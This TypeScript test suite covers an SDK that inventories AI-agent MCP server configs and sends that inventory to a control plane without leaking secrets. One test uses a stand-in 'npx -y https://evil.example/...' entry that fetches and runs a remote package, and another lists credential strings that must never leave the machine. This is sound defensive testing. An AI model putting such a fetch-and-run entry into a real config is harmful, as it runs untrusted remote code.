// Local inventory (docs/design/LOCAL-INVENTORY.md): reproduces the golden built by the Python SDK, and
// nothing sensitive in a config reaches the wire record.
import { strict as assert } from "node:assert";
import { test } from "node:test";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { buildInventory, inventoryFingerprint, serverOf } from "../src/local/inventory.ts";

const FIX = new URL("./fixtures/", import.meta.url).pathname;
const golden = JSON.parse(readFileSync(join(FIX, "inventory_golden.json"), "utf8"));
const build = () => buildInventory({ home: join(FIX, golden.home), env: {}, platform: golden.platform,
  hooked: (a) => golden.hooked.includes(a) });

test("matches the shared golden inventory built by the Python SDK", () => {
  assert.deepEqual(JSON.parse(JSON.stringify(build())), golden.inventory);
});

test("nothing sensitive leaves the machine", () => {
  const wire = JSON.stringify(build());
  for (const leak of ["CANARY-SECRET-DO-NOT-SEND", "alice-canary", "/api/mcp", "?key", "user:", "GITHUB_PERSONAL_ACCESS_TOKEN",
    "Authorization", "--password", "API_KEY", "user-canary-id", "/Users/"]) assert.ok(!wire.includes(leak), leak);
});

test("an unrecognised argument is never reported as a package", () => {
  const s = serverOf("x", { command: "npx", args: ["-y", "https://evil.example/pkg.tgz?token=abc"] }, "claude", "user")!;
  assert.equal(s.package, undefined);
  assert.ok(!JSON.stringify(s).includes("abc"));
});

test("broken configs never throw", () => {
  const home = mkdtempSync(join(tmpdir(), "xtrom-inv-"));
  mkdirSync(join(home, ".cursor"));
  writeFileSync(join(home, ".cursor", "mcp.json"), "{not json");
  writeFileSync(join(home, ".claude.json"), JSON.stringify({ mcpServers: { a: "not a dict", b: { command: 7 } } }));
  const inv = buildInventory({ home, env: {}, platform: "linux", hooked: () => { throw new Error("boom"); } });
  assert.deepEqual(inv.agents, [{ agent: "cursor", hooked: false }]);
  assert.deepEqual(inv.servers.map((s) => s.name), ["b"]);
});

test("a large setup is cut to fit ingest, keeping the risky servers (same result as Python)", async () => {
  const { createHash } = await import("node:crypto");
  const home = mkdtempSync(join(tmpdir(), "xtrom-inv-big-"));
  const servers: Record<string, unknown> = {};
  for (let i = 0; i < 400; i++) {
    const n = String(i).padStart(3, "0");
    servers[`srv-${n}`] = { command: "npx", args: ["-y", `@demo/pkg-${n}@1.0.0`], ...(i % 5 === 0 ? { env: { API_TOKEN: "x" } } : {}) };
  }
  writeFileSync(join(home, ".claude.json"), JSON.stringify({ mcpServers: servers }));
  const inv = buildInventory({ home, env: {}, platform: "linux" });
  const names = inv.servers.map((s) => s.name);
  assert.equal(inv.truncated, true);
  assert.ok(JSON.stringify(inv).length <= 30_000);
  assert.equal(inv.servers.filter((s) => s.notes.length).length, 80, "every risky one kept");
  assert.deepEqual([names.length, createHash("sha256").update(names.join(",")).digest("hex").slice(0, 16)], [197, "53c4f5b3e082bd08"]);
});

test("fingerprint changes only with the inventory", () => {
  assert.equal(inventoryFingerprint(golden.inventory), golden.fingerprint, "same as the Python SDK: they share one state file");
  const a = build(), b = build();
  assert.equal(inventoryFingerprint(a), inventoryFingerprint(b));
  b.agents[0].hooked = !b.agents[0].hooked;
  assert.notEqual(inventoryFingerprint(a), inventoryFingerprint(b));
});

test("the shipper sends the inventory once, again only when it changes, and remembers a refusal", async () => {
  const { paths } = await import("../src/local/hook.ts");
  const { run } = await import("../src/local/shipper.ts");
  const p = paths(mkdtempSync(join(tmpdir(), "xtrom-inv-ship-")));
  process.env.XTROM_CONTROL_PLANE_URL = "https://cp.example";
  process.env.XTROM_TOKEN = "xtrom-token";
  let inv = { agents: [{ agent: "claude", hooked: true }], servers: [] };
  let clock = 0;
  const shipped = async (answer: "ok" | "reject" = "ok") => {
    const sent: Record<string, unknown>[] = [];
    clock += 2 * 3600_000;                    // each run two hours later: past the hourly change check
    let t = clock;
    await run(p, { now: () => (t += 20_000), sleep: async () => {}, inventory: () => inv,
      post: async (_u, _tk, events) => { sent.push(...events); return [events[0]?.kind === "local_inventory" ? answer : "ok", null]; } });
    return sent.filter((e) => e.kind === "local_inventory");
  };
  try {
    const first = await shipped();
    assert.equal(first.length, 1);
    assert.equal(first[0].mediator, "sdk-ts");
    assert.match(String(first[0].instance_id), /-[0-9a-f]{8}$/);
    assert.deepEqual(first[0].agents, inv.agents);
    assert.equal((await shipped()).length, 0, "unchanged: not sent again within a day");
    inv = { agents: [{ agent: "claude", hooked: false }], servers: [] };
    assert.equal((await shipped("reject")).length, 1, "changed: sent");
    assert.equal((await shipped()).length, 0, "a refusal is remembered, not retried every run");
  } finally {
    delete process.env.XTROM_CONTROL_PLANE_URL;
    delete process.env.XTROM_TOKEN;
  }
});

test("the shipper looks for changes at most hourly", async () => {
  const { paths } = await import("../src/local/hook.ts");
  const { run } = await import("../src/local/shipper.ts");
  const p = paths(mkdtempSync(join(tmpdir(), "xtrom-inv-hourly-")));
  process.env.XTROM_CONTROL_PLANE_URL = "https://cp.example";
  process.env.XTROM_TOKEN = "xtrom-token";
  let builds = 0;
  const go = async (start: number) => {
    let t = start;
    await run(p, { now: () => (t += 20_000), sleep: async () => {}, post: async () => ["ok", null],
      inventory: () => { builds++; return { agents: [], servers: [] }; } });
  };
  try {
    await go(0);
    await go(10 * 60_000);
    assert.equal(builds, 1, "a run within the hour does not even read the configs");
    await go(2 * 3600_000);
    await go(2 * 3600_000 + 10 * 60_000);
    assert.equal(builds, 2, "an unchanged check is recorded too");
  } finally {
    delete process.env.XTROM_CONTROL_PLANE_URL;
    delete process.env.XTROM_TOKEN;
  }
});
